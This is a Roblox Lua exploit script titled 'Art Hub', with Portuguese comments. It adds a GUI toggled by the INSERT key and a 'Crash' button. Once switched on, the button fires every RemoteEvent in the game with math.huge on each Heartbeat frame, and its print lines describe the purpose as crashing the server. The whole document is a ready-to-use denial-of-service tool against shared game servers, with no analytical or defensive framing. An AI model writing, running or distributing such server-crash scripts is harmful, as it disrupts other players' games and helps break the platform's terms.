-- ⚡ Art Hub - Só Crash (Estilo da tua foto) 💥
-- Título "Art Hub" azul neon + botão grande "Crash"

local Players = game:GetService("Players")
local RunService = game:GetService("RunService")
local TeleportService = game:GetService("TeleportService")
local UserInputService = game:GetService("UserInputService")
local player = Players.LocalPlayer

local crashing = false
local crashConn

-- UI IDÊNTICA À IMAGEM (só mudou o título)
local sg = Instance.new("ScreenGui")
sg.Name = "ArtHub"
sg.ResetOnSpawn = false
sg.Parent = player.PlayerGui

local mf = Instance.new("Frame")
mf.Size = UDim2.new(0, 300, 0, 200)
mf.Position = UDim2.new(0.5, -150, 0.5, -100)
mf.BackgroundColor3 = Color3.fromRGB(0, 0, 0)  -- Preto
mf.BorderSizePixel = 2
mf.BorderColor3 = Color3.fromRGB(0, 100, 255)  -- Borda azul
mf.Visible = false
mf.Parent = sg

-- Título "Art Hub" azul neon (mudado de Ajjan GUI)
local title = Instance.new("TextLabel", mf)
title.Size = UDim2.new(1, 0, 0, 60)
title.BackgroundTransparency = 1
title.Text = "Art Hub"
title.TextColor3 = Color3.fromRGB(0, 200, 255)
title.TextSize = 40
title.Font = Enum.Font.Arcade
title.Parent = mf

-- Botão grande "Crash"
local btn = Instance.new("TextButton", mf)
btn.Size = UDim2.new(0.8, 0, 0, 80)
btn.Position = UDim2.new(0.1, 0, 0.4, 0)
btn.BackgroundColor3 = Color3.fromRGB(0, 80, 255)  -- Azul forte
btn.Text = "Crash"
btn.TextColor3 = Color3.new(1, 1, 1)
btn.TextSize = 50
btn.Font = Enum.Font.Arcade
btn.Parent = mf

btn.MouseButton1Click:Connect(function()
    crashing = not crashing
    if crashing then
        btn.Text = "Crash ON"
        btn.BackgroundColor3 = Color3.fromRGB(255, 50, 50)  -- Vermelho quando ON
        crashConn = RunService.Heartbeat:Connect(function()
            for _, rem in ipairs(game:GetDescendants()) do
                if rem:IsA("RemoteEvent") then
                    pcall(function()
                        rem:FireServer(math.huge)
                    end)
                end
            end
        end)
        print("💥 Server Crash ATIVADO!")
    else
        btn.Text = "Crash"
        btn.BackgroundColor3 = Color3.fromRGB(0, 80, 255)
        if crashConn then
            crashConn:Disconnect()
        end
        print("💥 Server Crash DESATIVADO")
    end
end)

-- Abre/fecha com INSERT
UserInputService.InputBegan:Connect(function(input)
    if input.KeyCode == Enum.KeyCode.Insert then
        mf.Visible = not mf.Visible
    end
end)

print("⚡ Art Hub Crash carregado! Press INSERT pra abrir!")
